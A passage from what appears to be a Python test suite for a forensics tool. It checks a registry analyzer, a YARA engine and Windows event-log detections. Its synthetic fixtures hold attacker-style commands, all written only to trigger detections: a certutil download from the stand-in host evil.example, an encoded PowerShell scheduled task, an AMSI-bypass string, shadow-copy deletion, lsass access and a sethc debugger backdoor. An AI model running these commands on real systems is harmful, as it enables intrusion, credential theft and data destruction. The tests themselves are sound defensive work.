        for want in [("high", "Automatic logon is on and the password is stored in the registry"),
                     ("high", "Debugger set for sethc.exe (Image File Execution Options)"),
                     ("high", "Autostart entry Updater (Run (all users)) script host or download cradle"),
                     ("high", "Autostart entry Evil (Run (this user)) script host or download cradle"),
                     ("medium", "Autostart entry Helper (Run (all users)) runs from a user-writable folder"),
                     ("medium", "Service that starts by itself runs from a user-writable folder: EvilSvc"),
                     ("medium", "The Guest account is enabled"), ("medium", "Account Guest needs no password")]:
            self.assertIn(want, titles)
        self.assertIn("DefaultPassword: Summer2026!", next(f["evidence"] for f in d["findings"] if f["title"].startswith("Automatic logon")))
        self.assertEqual([f["level"] for f in d["findings"]], sorted((f["level"] for f in d["findings"]), key=["high", "medium", "low"].index))
        self.assertFalse(any("OneDrive" in f["evidence"] or "Winlogon Shell" in f["title"] for f in d["findings"]))
        json.dumps(d)
        # the command line prints the decoded tables and exits 2 on a high finding
        with tempfile.TemporaryDirectory() as tmp:
            hp = os.path.join(tmp, "SYNTH.hive")
            with open(hp, "wb") as fh: fh.write(self.build_hive(tree, "SYNTH"))
            r = subprocess.run([sys.executable, SCRIPT, "--regf", hp], env=ENV, stdout=subprocess.PIPE, stdin=subprocess.DEVNULL, timeout=60)
        out = r.stdout.decode("utf-8", "replace")
        self.assertEqual(r.returncode, 2)
        for part in ("Programs this user started (UserAssist) (2)", "%ProgramFiles%\\Mozilla Firefox\\firefox.exe", "USB storage devices (USBSTOR)",
                     "Debugger set for sethc.exe", "Computer name:", "DESKTOP-TEST", "Programs Windows checked (ShimCache) (300)", "… and 260 more"):
            self.assertIn(part, out)

    def test_artifacts_robust(self):
        """Hostile or odd data in the known keys: short values, wrong types, a broken big-data record, an old ShimCache layout."""
        import struct
        S, B, D = 1, 3, 4
        tree = ("ROOT", [], [
            ("Select", [("Current", B, b"\x01")]),                                  # too short for a DWORD
            ("ControlSet001", [], [("Control", [], [("Session Manager", [], [("AppCompatCache", [("AppCompatCache", B, struct.pack("<I", 0xBADC0FEE) + b"\0" * 200)])])])]),
            ("SAM", [], [("Domains", [], [("Account", [], [("Users", [], [("000003E9", [("F", B, b"\x01\x02")]),
                                                                            ("Names", [], [("bob", [("", 0x3E9, b"")]), ("ghost", [])])])])])]),
            ("Software", [], [("Microsoft", [], [("Windows", [], [("CurrentVersion", [], [("Explorer", [], [
                ("UserAssist", [], [("{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}", [], [("Count", [("abc", B, b"\x01"), ("def", S, "x".encode("utf-16-le"))])])]),
                ("RecentDocs", [("0", B, b"\x41"), ("MRUListEx", B, b"\x00\x00\x00\x00\x05\x00\x00\x00\xff\xff\xff\xff")]),
                ("RunMRU", [("MRUList", S, b"")])])])])])])])
        d = dork.analyze_regf(self.build_hive(tree))
        a = {x["id"]: x for x in d["artifacts"]}
        self.assertEqual(a["shimcache"]["rows"], [])
        self.assertIn("pre-Windows 10 layout", a["shimcache"]["note"])
        self.assertEqual(a["sam"]["rows"], [["bob", "1001", "", "", "", "", "", ""]])
        self.assertNotIn("userassist", a)
        self.assertEqual(a["recentdocs"]["rows"], [[1, "\ufffd"]])                   # one stray byte; the missing "5" is skipped
        dirty = bytearray(self.build_hive(("ROOT", [], [])))
        dirty[4:8] = struct.pack("<I", 7)                                             # primary 7, secondary 0
        d = dork.analyze_regf(bytes(dirty))
        self.assertTrue(d["dirty"])
        self.assertIn("transaction logs (.LOG1/.LOG2)", d["warnings"][0])
        self.assertFalse(dork.analyze_regf(self.build_hive(("ROOT", [], [])))["dirty"])
        hive = bytearray(self.build_hive(("ROOT", [("Big", B, b"x" * 20000)], [])))
        i = hive.index(b"db")
        hive[i + 4:i + 8] = struct.pack("<I", 0x7FFFFFF0)                               # the segment list points nowhere
        d = dork.analyze_regf(bytes(hive))
        self.assertNotIn("error", d)
        json.dumps(d)


class TestYara(unittest.TestCase):
    DATA = b"MZ\x90\x00 this file mentions PowerShell and \xde\xad\x00\x00\xbe\xef and http://10.0.0.1/c2"

    def _res(self, rules, data=None, **kw):
        return dork.yara_scan(rules, self.DATA if data is None else data, **kw)

    def _m(self, rules, data=None, **kw):
        r = self._res(rules, data, **kw)
        self.assertEqual(r.get("errors"), [], r)
        return r["match_count"]

    def test_text_hex_regex_and(self):
        rules = r"""
rule Combo {
  strings:
    $a = "powershell" nocase
    $hex = { DE AD [1-4] BE EF }
    $re = /https?:\/\/[0-9.]+\/c2/
  condition:
    $a and $hex and $re
}"""
        rr = self._res(rules)["rules"][0]
        self.assertTrue(rr["matched"])
        self.assertEqual({s["id"] for s in rr["strings"]}, {"a", "hex", "re"})
        a = [s for s in rr["strings"] if s["id"] == "a"][0]
        self.assertEqual((a["offsets"], a["lengths"], a["first"]["text"]), (["0x18"], [10], "PowerShell"))

    def test_of_them_and_counts(self):
        rules = """
rule Nof {
  strings:
    $x = "powershell" nocase
    $y = "absent-string"
    $z = "MZ"
  condition:
    2 of them and #z == 1 and none of ($y)
}"""
        self.assertEqual(self._m(rules), 1)
        self.assertEqual(self._m('rule p { strings: $a = "s" condition: 50% of them and #a in (0..22) == 2 }'), 1)

    def test_uint_and_filesize(self):
        self.assertEqual(self._m("rule MZ { condition: uint16(0) == 0x5A4D and filesize > 10 }"), 1)
        self.assertEqual(self._m("rule Big { condition: filesize > 10MB }"), 0)
        self.assertEqual(self._m("rule BE { condition: uint16be(0) == 0x4D5A and int8(2) == -112 }"), 1)

    def test_wide_and_fullword(self):
        data = b"\x00" + "SECRET".encode("utf-16-le") + b" wordboundary "
        self.assertEqual(self._m('rule W { strings: $w = "SECRET" wide condition: $w }', data), 1)
        self.assertEqual(self._m('rule F { strings: $f = "wordboundary" fullword condition: $f }', data), 1)
        self.assertEqual(self._m('rule F { strings: $f = "word" fullword condition: $f }', data), 0)

    def test_positional_operators(self):
        r = 'rule p { strings: $a = "PowerShell" condition: $a at 24 and @a[1] == 24 and !a[1] == 10 and $a in (20..30) }'
        self.assertEqual(self._m(r), 1)
        self.assertEqual(self._m('rule p { strings: $a = "PowerShell" condition: $a at 23 }'), 0)

    def test_loops_and_undefined(self):
        d = b"abc abc abc"
        self.assertEqual(self._m('rule l { strings: $a = "abc" condition: for all i in (1..#a) : (@a[i] % 4 == 0) }', d), 1)
        self.assertEqual(self._m('rule l { strings: $a = "abc" condition: for any i in (1..3) : (uint8(@a[i] + 1) == 0x62) }', d), 1)
        # a loop with no iterations is false; an undefined value is not true and not false
        self.assertEqual(self._m('rule l { strings: $a = "zzz" condition: for all i in (1..#a) : (true) }', d), 0)
        self.assertEqual(self._m("rule u { condition: not defined uint32(100) and ((uint8(500) == 0) or true) }", d), 1)
        self.assertEqual(self._m("rule u { condition: not (uint8(500) == 0) }", d), 0)     # not undefined = undefined
        self.assertEqual(self._m('rule s { strings: $a = "abc" condition: for 2 of ($a) : ($ at 0) or for all of them : (# == 3) }', d), 1)

    def test_xor_and_base64(self):
        import base64
        secret = b"http://evil.example/payload"
        data = b"junk" + bytes(c ^ 0x5A for c in secret) + b"junk" + base64.b64encode(b"xx" + secret + b"yy")
        self.assertEqual(self._m('rule x { strings: $s = "evil.example" xor condition: $s }', data), 1)
        self.assertEqual(self._m('rule x { strings: $s = "evil.example" xor(0x01-0x10) condition: $s }', data), 0)
        self.assertEqual(self._m('rule b { strings: $s = "evil.example/payload" base64 condition: $s }', data), 1)

    def test_rule_references_private_and_global(self):
        rules = """
private rule IsMZ { condition: uint16(0) == 0x5A4D }
rule UsesIt : tag1 tag2 { meta: author = "x" score = 7 condition: IsMZ and 1 of (IsM*) }
"""
        r = self._res(rules)
        self.assertEqual(r["match_count"], 1)                   # the private rule is not counted
        self.assertEqual(r["rules"][1]["tags"], ["tag1", "tag2"])
        self.assertEqual(r["rules"][1]["meta"], [["author", "x"], ["score", 7]])
        g = self._res("global rule G { condition: filesize > 1MB } rule R { condition: true }")
        self.assertEqual(g["match_count"], 0)                   # a failed global rule switches the others off

    def test_externals(self):
        rules = 'rule e { condition: fname iendswith ".EXE" and size_limit > 10 and is_mail and ratio > 0.5 }'
        ext = {"fname": "invoice.exe", "size_limit": 20, "is_mail": True, "ratio": 0.75}
        self.assertEqual(self._m(rules, externals=ext), 1)
        self.assertEqual(dork.yara_parse_externals(["a=1", "b=true", "c=0x10", "d=1.5", 'e="x y"', "f=text"]),
                         ({"a": 1, "b": True, "c": 16, "d": 1.5, "e": "x y", "f": "text"}, []))
        self.assertTrue(dork.yara_parse_externals(["novalue"])[1])

    def test_modules_hash_math_pe(self):
        import hashlib
        data = TestPE.make_pe()
        md5 = hashlib.md5(data).hexdigest()
        rules = """
import "pe"
import "hash"
import "math"
rule M {
  condition:
    pe.is_pe and pe.number_of_sections == 1 and pe.sections[0].name == ".text" and
    pe.imports("kernel32.dll", "ExitProcess") and pe.imphash() == "f9ade0aa18f660a34a4fa23392e21838" and
    pe.machine == pe.MACHINE_I386 and not pe.is_dll() and
    hash.md5(0, filesize) == "%s" and math.entropy(0, filesize) < 8.0
}""" % md5
        self.assertEqual(self._m(rules, data), 1)
        # on a file that is not a PE every pe value is undefined, so the rule is simply false
        self.assertEqual(self._m('import "pe" rule p { condition: pe.number_of_sections > 0 }', b"not a pe"), 0)

    def test_errors_and_warnings(self):
        r = self._res("rule PE { condition: pe.number_of_sections > 2 }")
        self.assertIn("No rule compiled", r["error"])
        self.assertIn('import "pe"', r["errors"][0]["error"])
        r = self._res('rule ok { condition: true }\nrule bad {\n condition: foo }\nrule ok2 { condition: true }')
        self.assertEqual(r["match_count"], 2)                   # one bad rule does not stop the others
        self.assertEqual(r["errors"][0]["rule"], "bad")
        self.assertIn("line 3", r["errors"][0]["error"])
        self.assertIn('undefined identifier "foo"', r["errors"][0]["error"])
        r = self._res('rule w { strings: $a = "x" condition: 0 of them }')
        self.assertTrue(any("none" in w for w in r["warnings"]))
        for bad in ('rule u { strings: $a = "x" $b = "y" condition: $a }',          # unreferenced string
                    "rule o { condition: 0x7FFFFFFFFFFFFFFF + 1 > 0 }",            # constant overflow
                    "rule r { strings: $a = /(|abc)ef/ condition: $a }",           # empty alternative
                    "rule r { strings: $a = /((((((((a){4}){4}){4}){4}){4}){4}){4}){4}/ condition: $a }",
                    "rule d { condition: true } rule d { condition: true }"):
            self.assertTrue(self._res(bad)["errors"], bad)

    def test_regex_semantics(self):
        self.assertEqual(self._m(r"rule r { strings: $a = /\babc/ wide condition: $a }",
                                 b"x\x00a\x00b\x00c\x00"), 0)              # libyara's wide \b
        self.assertEqual(self._m(r"rule r { strings: $a = /\babc/ wide condition: $a }",
                                 b" \x00a\x00b\x00c\x00"), 1)
        self.assertEqual(self._m(r"rule r { strings: $a = /[\w-z]+q/ condition: $a }", b"wxyzq"), 1)
        self.assertEqual(self._m(r"rule r { strings: $a = /((((a{0}){4}){4}){4})b/ condition: $a }", b"b"), 1)
        self.assertEqual(self._m(r'rule m { condition: "Hello" matches /^hel+o$/i }'), 1)

    def test_libyara_test_vectors(self):
        # (rule, data, rules expected to match) — taken from YARA's tests/test-rules.c
        cases = [
            ("rule test { condition: 2 + 3 * 2 == 8 and 7 \\ 2 == 3 and -7 % 3 == -1 }", None, 1),
            ("rule test { condition: 1 << 64 == 0 and 0x10 >> 4 == 1 and ~0 == -1 }", None, 1),
            ("rule test { condition: 1.5 + 1 == 2.5 and 1 \\ 2.0 == 0.5 }", None, 1),
            ('rule test { condition: "abc" contains "b" and "abc" iendswith "BC" and "ab" iequals "AB" }', None, 1),
            ('rule test { strings: $a = "ssi" condition: #a == 2 }', b"mississippi", 1),
            ('rule test { strings: $a = "ssi" condition: @a[2] == 5 }', b"mississippi", 1),
            ('rule test { strings: $a = { 6D [1-3] 73 } condition: !a == 3 }', b"mississippi", 1),
            ('rule test { strings: $a = { 69 ( 73 | 70 ) } condition: #a == 3 }', b"mississippi", 1),
            ('rule test { strings: $a = /s{2}i/ condition: $a at 2 }', b"mississippi", 1),
            ("rule test { condition: for any i in (1, 2, 3) : (i == 2) }", None, 1),
            ("rule test { condition: for 3 i in (1..5) : (i > 2) }", None, 1),
            ("rule test { condition: for all i in (1..3) : (for any j in (i..3) : (j == 3)) }", None, 1),
            ("rule a { condition: true } rule b { condition: 1 of (a) }", None, 2),
            ("rule a { condition: false } rule b { condition: none of (a) }", None, 1),
            ("rule a1 { condition: true } rule a2 { condition: false } rule b { condition: 50% of (a*) }", None, 2),
            ("rule test { condition: uint32(0) == 0x6D6D7564 }", None, 1),      # "dummy"
            ("rule test { condition: not defined uint8(99) and (uint8(99) == 0 or true) }", None, 1),
            ("rule test { condition: not uint8(99) == 0 }", None, 0),
        ]
        for rule, data, want in cases:
            with self.subTest(rule=rule):
                self.assertEqual(self._m(rule, b"dummy" if data is None else data), want)

    def test_no_rules(self):
        self.assertIn("No rules found", self._res("")["error"])
        r = self._res("this is not a rule")
        self.assertIn("No rule compiled", r["error"])
        self.assertIn('found "this"', r["errors"][0]["error"])

    def test_route_post_framed(self):
        import json as _json, struct
        rules = b'rule Mz { condition: uint16(0) == 0x5A4D }'
        body = struct.pack("<I", len(rules)) + rules + self.DATA
        st, ct, resp, _ = dork.web_route_post("/api/yara", body)
        self.assertEqual(st, 200)
        self.assertEqual(_json.loads(resp)["match_count"], 1)

    def test_route_post_externals(self):
        import json as _json, struct
        rules = b'rule E { condition: tag == "abc" and n == 3 }'
        body = struct.pack("<I", len(rules)) + rules + self.DATA
        st, ct, resp, _ = dork.web_route_post("/api/yara?d=tag%3Dabc&d=n%3D3", body)
        self.assertEqual((st, _json.loads(resp)["match_count"]), (200, 1))
        st, ct, resp, _ = dork.web_route_post("/api/yara?d=broken", body)
        self.assertEqual(st, 400)

    def test_route_post_no_rules(self):
        import json as _json, struct
        st, ct, resp, _ = dork.web_route_post("/api/yara", struct.pack("<I", 0) + b"somefiledata")
        self.assertEqual(st, 400)
        self.assertIn("error", _json.loads(resp))

    def test_cli_exit_codes(self):
        import tempfile
        with tempfile.TemporaryDirectory() as td:
            rp, fp = os.path.join(td, "r.yar"), os.path.join(td, "f.bin")
            with open(rp, "w") as fh:
                fh.write('rule t { condition: uint16(0) == 0x5A4D and flag }')
            with open(fp, "wb") as fh:
                fh.write(self.DATA)
            rcs = []
            for argv in (["--yara", rp, fp, "-d", "flag=true"], ["--yara", rp, fp, "-dflag=false"], ["--yara", rp]):
                buf = io.StringIO()
                with mock.patch.object(sys, "argv", ["dork.py"] + argv), redirect_stdout(buf), redirect_stderr(io.StringIO()):
                    rcs.append(dork.cli_main())
                dork.CLI_MODE = False
            self.assertEqual(rcs, [2, 0, 1])


def _build_evtx_fixture():
    """Build a minimal but real 2-record EVTX file from scratch. Everything is
    laid out in place so inline Name offsets resolve. Record 1 inlines the
    template definition; record 2 back-references it. Each record carries its
    <EventData> as an embedded-BinXML (type 0x21) substitution."""
    import struct

    def u16(v): return struct.pack("<H", v)
    def u32(v): return struct.pack("<I", v)
    def u64(v): return struct.pack("<Q", v)
    def ws(s): return s.encode("utf-16-le")

    b = bytearray(512)   # chunk header reserved
    names = {}

    def emit_name(s):
        o = len(b)
        b.extend(u32(0) + u16(0) + u16(len(s)) + ws(s) + u16(0))
        names[s] = o

    def open_start(name, attrs=False):
        b.extend(bytes([0x41 if attrs else 0x01]) + u16(0xffff) + u32(0))
        if name in names:
            b.extend(u32(names[name]))
        else:
            b.extend(u32(len(b) + 4)); emit_name(name)

    def attribute(name):
        b.extend(bytes([0x06]))
        if name in names:
            b.extend(u32(names[name]))
        else:
            b.extend(u32(len(b) + 4)); emit_name(name)

    def value_wstr(s): b.extend(bytes([0x05, 0x01]) + u16(len(s)) + ws(s))

    def emit_template():
        b.extend(bytes([0x0f, 0x01, 0x01, 0x00]))
        open_start("Event"); b.append(0x02)
        open_start("System"); b.append(0x02)
        open_start("Provider", True); b.extend(u32(0)); attribute("Name")
        b.extend(bytes([0x0d]) + u16(0) + bytes([0x01])); b.append(0x03)
        open_start("EventID"); b.append(0x02); b.extend(bytes([0x0d]) + u16(1) + bytes([0x06])); b.append(0x04)
        open_start("Level"); b.append(0x02); b.extend(bytes([0x0d]) + u16(2) + bytes([0x04])); b.append(0x04)
        open_start("Computer"); b.append(0x02); b.extend(bytes([0x0d]) + u16(3) + bytes([0x01])); b.append(0x04)
        b.append(0x04)                                   # /System
        b.extend(bytes([0x0e]) + u16(4) + bytes([0x21]))  # EventData embedded binxml
        b.append(0x04)                                   # /Event
        b.append(0x00)                                   # EOF

    def emit_eventdata(user, logonid):
        b.extend(bytes([0x0f, 0x01, 0x01, 0x00]))
        open_start("EventData"); b.append(0x02)
        open_start("Data", True); b.extend(u32(0)); attribute("Name"); value_wstr("User"); b.append(0x02)
        value_wstr(user); b.append(0x04)
        open_start("Data", True); b.extend(u32(0)); attribute("Name"); value_wstr("LogonId"); b.append(0x02)
        value_wstr(logonid); b.append(0x04)
        b.append(0x04); b.append(0x00)

    def build_record(rid, ft, inline_def, defoff, user, logonid):
        rec_start = len(b)
        b.extend(b"\x2a\x2a\x00\x00")
        size_pos = len(b); b.extend(u32(0))
        b.extend(u64(rid) + u64(ft))
        b.extend(bytes([0x0f, 0x01, 0x01, 0x00]))
        b.extend(bytes([0x0c, 0x01]) + u32(0x1101))
        if inline_def:
            this_def = len(b) + 4
            b.extend(u32(this_def))
            b.extend(u32(0) + b"\x11" * 16)
            dsz = len(b); b.extend(u32(0))
            fstart = len(b); emit_template()
            struct.pack_into("<I", b, dsz, len(b) - fstart)
            used_def = this_def
        else:
            b.extend(u32(defoff)); used_def = defoff
        subs = [(0x01, ws("Microsoft-Windows-Test")),
                (0x06, u16(4624) if rid == 101 else u16(1102)),
                (0x04, bytes([0 if rid == 101 else 4])),
                (0x01, ws("TEST-PC")),
                (0x21, None)]
        b.extend(u32(len(subs)))
        desc = [len(b) + i * 4 for i in range(len(subs))]
        b.extend(b"\x00\x00\x00\x00" * len(subs))
        for i, (vt, raw) in enumerate(subs):
            vstart = len(b)
            if vt == 0x21:
                emit_eventdata(user, logonid)
            else:
                b.extend(raw)
            struct.pack_into("<HBB", b, desc[i], len(b) - vstart, vt, 0)
        b.append(0x00)
        tail = len(b); b.extend(u32(0))
        total = len(b) - rec_start
        struct.pack_into("<I", b, size_pos, total)
        struct.pack_into("<I", b, tail, total)
        return used_def

    defoff = build_record(101, 130000000000000000, True, 0, "SYSTEM", "0x3e7")
    build_record(102, 130000000100000000, False, defoff, "Administrator", "0x1f4e3")

    struct.pack_into("<8sQQQQ", b, 0, b"ElfChnk\x00", 101, 102, 101, 102)
    struct.pack_into("<I", b, 0x28, 128)
    struct.pack_into("<I", b, 0x30, len(b))
    if len(b) < 65536:
        b.extend(b"\x00" * (65536 - len(b)))

    fh = bytearray(4096)
    fh[0:8] = b"ElfFile\x00"
    struct.pack_into("<Q", fh, 0x18, 103)
    struct.pack_into("<I", fh, 0x20, 128)
    struct.pack_into("<H", fh, 0x24, 1)
    struct.pack_into("<H", fh, 0x26, 3)
    struct.pack_into("<H", fh, 0x28, 4096)
    struct.pack_into("<H", fh, 0x2a, 1)
    return bytes(fh) + bytes(b)


class TestEvtx(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.data = _build_evtx_fixture()
        cls.res = dork.analyze_evtx(cls.data)

    def test_signature_and_counts(self):
        self.assertNotIn("error", self.res)
        self.assertEqual(self.res["record_count"], 2)
        self.assertEqual(self.res["chunks"], 1)
        self.assertEqual(self.res["rendered"], 2)

    def test_parse_evtx_record_ids(self):
        recs, nchunks = dork.parse_evtx(self.data)
        self.assertEqual([r["id"] for r in recs], [101, 102])
        self.assertEqual(nchunks, 1)

    def test_fields_decoded(self):
        r0 = self.res["records"][0]
        self.assertEqual(r0["event_id"], "4624")
        self.assertEqual(r0["computer"], "TEST-PC")
        self.assertEqual(r0["provider"], "Microsoft-Windows-Test")
        self.assertIn("Microsoft-Windows-Test", r0["xml"])

    def test_embedded_eventdata_binxml(self):
        # the <EventData> block comes from a type-0x21 embedded-BinXML substitution
        r0 = self.res["records"][0]
        self.assertIn('<Data Name="User">SYSTEM</Data>', r0["xml"])
        self.assertIn('<Data Name="LogonId">0x3e7</Data>', r0["xml"])

    def test_template_backreference(self):
        # record 102 reuses record 101's template by back-reference
        r1 = self.res["records"][1]
        self.assertEqual(r1["event_id"], "1102")
        self.assertIn('<Data Name="User">Administrator</Data>', r1["xml"])

    def test_notable_grouped_and_ranked(self):
        # notable is grouped: one row per distinct Event ID, with a count
        notes = {n["event_id"]: n for n in self.res["notable"]}
        self.assertIn("1102", notes)
        self.assertEqual(notes["1102"]["level"], "high")
        self.assertEqual(notes["1102"]["count"], 1)
        self.assertIn("cleared", notes["1102"]["note"].lower())
        # high severity sorts first
        self.assertEqual(self.res["notable"][0]["level"], "high")

    def test_high_events_carry_xml(self):
        # the log-cleared (1102) event is high severity -> listed individually with XML
        he = {n["event_id"]: n for n in self.res["high_events"]}
        self.assertIn("1102", he)
        self.assertIn("<Event", he["1102"]["xml"])
        self.assertEqual(he["1102"]["record_id"], 102)

    def test_not_evtx(self):
        self.assertIn("error", dork.analyze_evtx(b"this is not an evtx file" * 200))
        self.assertIn("error", dork.analyze_evtx(b"ElfFile\x00short"))

    def test_route_post(self):
        st, ct, resp, _ = dork.web_route_post("/api/evtx", self.data)
        self.assertEqual(st, 200)
        body = json.loads(resp)
        self.assertEqual(body["record_count"], 2)
        self.assertEqual(body["id_notes"].get("1102", ""), "Security audit log cleared")

    def test_route_post_empty(self):
        st, ct, resp, _ = dork.web_route_post("/api/evtx", b"")
        self.assertEqual(st, 400)

    def test_detections(self):
        """The rules on synthetic records, rendered the way the parser renders them; benign events stay quiet."""
        import datetime, html as _html
        t0 = datetime.datetime(2026, 3, 1, 10, 0, 0)
        recs = []

        def ev(eid, provider, data, sec=0, user_data=""):
            xml = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="%s"/>'
                   '<EventID>%s</EventID><Computer>PC1</Computer></System>' % (provider, eid))
            xml += user_data or ("<EventData>" + "".join('<Data Name="%s">%s</Data>' % (k, _html.escape(v, quote=True)) for k, v in data.items()) + "</EventData>")
            recs.append({"id": len(recs) + 1, "time": (t0 + datetime.timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%SZ"), "xml": xml + "</Event>"})

        SEC, SYSMON = "Microsoft-Windows-Security-Auditing", "Microsoft-Windows-Sysmon"
        for i in range(12):                                                       # guessing one account
            ev("4625", SEC, {"TargetUserName": "bob", "TargetDomainName": "CORP", "Status": "0xc000006d", "SubStatus": "0xc000006a",
                             "LogonType": "10", "IpAddress": "5.6.7.8"}, sec=i * 10)
        for i in range(6):                                                        # spraying many accounts
            ev("4625", SEC, {"TargetUserName": f"user{i}", "SubStatus": "0xC0000064", "LogonType": "3", "IpAddress": "198.51.100.9"}, sec=200 + i * 30)
        ev("4624", SEC, {"TargetUserName": "bob", "TargetDomainName": "CORP", "LogonType": "10", "IpAddress": "5.6.7.8"}, sec=400)
        ev("4624", SEC, {"TargetUserName": "eve", "LogonType": "9", "LogonProcessName": "seclogo  ", "ProcessName": "C:\\x\\m.exe"}, sec=410)
        for u in ("SYSTEM", "DWM-1", "PC1$", "ANONYMOUS LOGON"):
            ev("4624", SEC, {"TargetUserName": u, "LogonType": "5"}, sec=420)
        ev("4624", SEC, {"TargetUserName": "alice", "LogonType": "2", "IpAddress": "-", "WorkstationName": "PC1"}, sec=430)
        ev("4732", SEC, {"TargetUserName": "Administrators", "TargetSid": "S-1-5-32-544", "MemberSid": "S-1-5-21-1-2-3-1005",
                         "SubjectUserName": "eve"}, sec=500)
        ev("4720", SEC, {"TargetUserName": "backdoor", "SubjectUserName": "eve"}, sec=505)
        ev("7045", "Service Control Manager", {"ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe"}, sec=510)
        ev("7045", "Service Control Manager", {"ServiceName": "Foo", "ImagePath": "\"C:\\Program Files\\Foo\\foo.exe\""}, sec=511)
        ev("4698", SEC, {"TaskName": "\\Updater", "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command>"
                         "<Arguments>-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA</Arguments></Exec></Actions></Task>"}, sec=520)
        ev("4698", SEC, {"TaskName": "\\Backup", "TaskContent": "<Task><Exec><Command>C:\\Program Files\\Backup\\b.exe</Command></Exec></Task>"}, sec=521)
        ev("4688", SEC, {"NewProcessName": "C:\\Windows\\System32\\vssadmin.exe", "CommandLine": "vssadmin.exe Delete Shadows /all /quiet"}, sec=530)
        ev("4688", SEC, {"NewProcessName": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c whoami /all",
                         "ParentProcessName": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}, sec=531)
        ev("4688", SEC, {"NewProcessName": "C:\\Windows\\notepad.exe", "CommandLine": "notepad.exe C:\\notes\\enc.txt",
                         "ParentProcessName": "C:\\Windows\\explorer.exe"}, sec=532)
        ev("4688", SEC, {"NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                         "CommandLine": "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\inventory.ps1"}, sec=533)
        ev("1", SYSMON, {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://evil.example/x.exe x.exe",
                         "ParentImage": "C:\\Windows\\System32\\cmd.exe"}, sec=540)
        ev("10", SYSMON, {"SourceImage": "C:\\Temp\\x.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1010"}, sec=550)
        ev("10", SYSMON, {"SourceImage": "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe",
                          "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1010"}, sec=551)
        ev("4104", "Microsoft-Windows-PowerShell", {"ScriptBlockText": "$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"}, sec=560)
        ev("5001", "Microsoft-Windows-Windows Defender", {"Product Name": "Microsoft Defender Antivirus"}, sec=570)
        for i in range(6):
            ev("4769", SEC, {"TargetUserName": "bob@CORP.LOCAL", "ServiceName": f"svc{i}", "TicketEncryptionType": "0x17", "Status": "0x0"}, sec=600 + i * 20)
        ev("4769", SEC, {"TargetUserName": "carol@CORP.LOCAL", "ServiceName": "PC1$", "TicketEncryptionType": "0x17", "Status": "0x0"}, sec=700)
        ev("4768", SEC, {"TargetUserName": "svc_legacy", "PreAuthType": "0", "Status": "0x0", "IpAddress": "::ffff:10.0.0.7"}, sec=710)
        ev("1102", "Microsoft-Windows-Eventlog", {}, sec=800, user_data="<UserData><LogFileCleared><SubjectUserName>eve</SubjectUserName></LogFileCleared></UserData>")
        d = dork.evtx_detect(recs)
        rules = {x["rule"]: x for x in d["detections"]}
        self.assertEqual(set(rules), {"brute-force", "spray", "fail-then-ok", "rdp-public", "pth", "admin-group", "user-created", "service-sus",
                                      "task-sus", "recovery-off", "office-shell", "discovery", "certutil", "lsass-access", "ps-amsi",
                                      "defender-off", "kerberoast", "asrep", "log-cleared"})
        self.assertEqual([x["level"] for x in d["detections"]][:1], ["high"])
        self.assertIn("bob: 12 failures in total, from 5.6.7.8", rules["brute-force"]["examples"][0]["detail"])
        self.assertIn("198.51.100.9: 6 accounts", rules["spray"]["examples"][0]["detail"])
        self.assertIn("12 failures in the 30 minutes before, then a remote desktop logon from 5.6.7.8", rules["fail-then-ok"]["examples"][0]["detail"])
        self.assertEqual((rules["lsass-access"]["count"], rules["service-sus"]["count"], rules["task-sus"]["count"]), (1, 1, 1))  # Defender, Foo, Backup: quiet
        self.assertIn("PSEXESVC", rules["service-sus"]["examples"][0]["detail"])
        self.assertEqual(rules["log-cleared"]["examples"][0]["detail"], "by eve (Security log)")
        self.assertEqual((rules["kerberoast"]["technique"], rules["pth"]["technique"]), ("T1558.003", "T1550.002"))
        self.assertTrue(all(x["advice"] for x in d["detections"]))
        self.assertFalse(any("notepad" in e["detail"] or "inventory.ps1" in e["detail"] for x in d["detections"] for e in x["examples"]))
        users = {(g["user"], g["logon_type"]): g for g in d["logons"]}
        self.assertEqual(set(users), {("CORP\\bob", "remote desktop"), ("eve", "new credentials (runas /netonly)"), ("alice", "interactive")})
        self.assertEqual(users[("alice", "interactive")]["source"], "PC1")
        fails = {g["user"]: g for g in d["failed_logons"]}
        self.assertEqual((fails["CORP\\bob"]["count"], fails["CORP\\bob"]["reason"], fails["CORP\\bob"]["source"]), (12, "wrong password", "5.6.7.8"))
        self.assertEqual(fails["user3"]["reason"], "no such user")
        self.assertEqual(d["failed_logons"][0]["user"], "CORP\\bob")                        # most attempts first
        self.assertEqual(dork.evtx_detect([]), {"detections": [], "logons": [], "failed_logons": []})
        json.dumps(d)
        self.assertEqual(self.res["detections"], [])                                       # the fixture's 1102 is not from the Eventlog provider
        self.assertIn("logons", self.res)

    def test_detection_windows_are_linear(self):
        """50,000 failures from one source: the sliding windows must not be quadratic."""
        import time as _t
        recs = [{"id": i, "time": "2026-03-01T10:%02d:%02dZ" % (i // 60 % 60, i % 60),
                 "xml": '<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4625</EventID></System><EventData>'
                        '<Data Name="TargetUserName">u%d</Data><Data Name="IpAddress">203.0.113.7</Data></EventData></Event>' % (i % 4)}
                for i in range(50000)]
        s0 = _t.time()
        d = dork.evtx_detect(recs)
        self.assertLess(_t.time() - s0, 20)
        self.assertNotIn("spray", {x["rule"] for x in d["detections"]})                  # 4 accounts only
        self.assertIn("brute-force", {x["rule"] for x in d["detections"]})


def _soc_har(entries):
